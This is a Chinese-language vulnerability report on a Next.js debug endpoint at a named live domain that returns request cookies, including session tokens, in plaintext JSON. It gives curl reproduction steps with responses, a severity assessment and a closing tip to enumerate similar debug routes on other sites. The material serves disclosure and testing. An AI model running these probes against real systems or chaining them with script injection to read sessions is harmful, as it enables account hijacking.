# Next.js /api/verify-cookies 零鉴权明文回显 Cookie

## 一、前置条件
- 目标 app.dzap.io 公网可达（Vercel 托管 Next.js）。
- 无需任何账号、Cookie、Token。
- **必须 `curl --noproxy '*'` 直连**：本机 mitmproxy 会让该域回 502，是本类目标最常见的假阴性来源。

## 二、复现步骤（照做可重现）

### 步骤 1 — 基线：无 Cookie
```bash
curl -sS -k --noproxy '*' -D - "https://app.dzap.io/api/verify-cookies"
```
```
HTTP/2 200
content-type: application/json
x-matched-path: /api/verify-cookies

{"ok":true,"message":"Cookies received by the Next server on this request","count":0,"cookies":[],"cookieHeaderPresent":false,"cookieHeaderLength":0}
```

### 步骤 2 — 核心：可控 Cookie 被原文反射
```bash
curl -sS -k --noproxy '*' \
  -H 'Cookie: SECRET_TEST_COOKIE=SuperSecretValue123; other=abc' \
  "https://app.dzap.io/api/verify-cookies"
```
```
HTTP/2 200
content-type: application/json

{"ok":true,"message":"Cookies received by the Next server on this request","count":2,
 "cookies":[{"name":"SECRET_TEST_COOKIE","valueLength":19},{"name":"other","valueLength":3}],
 "cookieHeaderPresent":true,"cookieHeaderLength":49,
 "cookieHeader":[["SECRET_TEST_COOKIE","SuperSecretValue123"],["other","abc"]]}
```

注意：`cookies[]` 只给 `name` + `valueLength`，但 `cookieHeader[]` 是 `[name, 明文value]` 二元组，**值本体直接落地在响应体里**。

### 步骤 3 — 确认泄露面覆盖真实鉴权类 Cookie 名
```bash
curl -sS -k --noproxy '*' -H 'Cookie: next-auth.session-token=test' \
  "https://app.dzap.io/api/verify-cookies"
```
```json
{"ok":true,"count":1,
 "cookies":[{"name":"next-auth.session-token","valueLength":4}],
 "cookieHeader":[["next-auth.session-token","test"]]}
```
换成 `sb-access-token=test` 同样原样回显 → 任意名称的会话凭据都可用该端点回读。

### 步骤 4 — 输入变化对照（证明是反射，不是固定串）
```bash
curl -sS -k --noproxy '*' -H 'Cookie: a=1' "https://app.dzap.io/api/verify-cookies"
# → "cookieHeader":[["a","1"]]
```

### 步骤 5 — 方法边界
```bash
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' -X POST "https://app.dzap.io/api/verify-cookies"
# → 405（Allow 头为空，仅 GET 可用）
```
`query` 参数不影响输出。

## 三、判据
1. HTTP 200 + `content-type: application/json`，且响应头带 `x-matched-path: /api/verify-cookies`（证明命中 Next 路由层，不是 CDN 兜底）。
2. `cookieHeader[][]` 中的 name/value 与请求头逐字节一致；改变输入 → 输出随之改变。
3. 无 Cookie 基线 `count=0 / cookieHeaderPresent=false`，与携带 Cookie 的 `count>0` 成对成立。
4. 端点无认证、无 CSRF token、无请求来源校验（`Origin`/`Referer` 不参与判断）。

## 四、影响与边界
- **可作 Cookie 注入判定 oracle**：任何"我注入的 Cookie 有没有真正到达 Next server"的疑问，一条 GET 即可读回结论（含 `cookieHeaderLength` 便于比对注入是否被网关截断）。
- **会话凭据读取面**：鉴权态 Cookie（`next-auth.session-token`、`sb-access-token` 等）以明文形态出现在 HTTP 响应体中。任何能诱使已登录用户浏览器发起该**同源 GET** 的载体（存储型/反射型 XSS、被引第三方脚本、恶意投递的同源页面）都可直接读走账号会话。
- **边界（如实记录）**：未观察到 `Access-Control-Allow-Origin` 头，**跨域直接读取不成立**；因此按 medium 而非 high 定级。若后续发现该端点被 `ACAO:*` 覆盖，应上调分级。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| 502 / connection reset | 走了本机或平台代理，加 `--noproxy '*'` |
| 405 | 用了 POST/PUT，本端点仅 GET |
| 404 且无 `x-matched-path` | 目标改版后已删除该调试路由 |
| 200 但返回 HTML | 打到了前端页面兜底，不是 `/api/*` 路由 |

## 六、横向复用要点
同类 Next.js 站点在迭代期常残留 `verify-*` / `debug-*` / `test-*` 调试路由。枚举 `/api/` 下此类命名后，统一用「无参基线 vs 带参反射」两发对照定性，再看响应头 `x-matched-path` 确认是否真进路由；不要因为一次 404 就放弃整个前缀。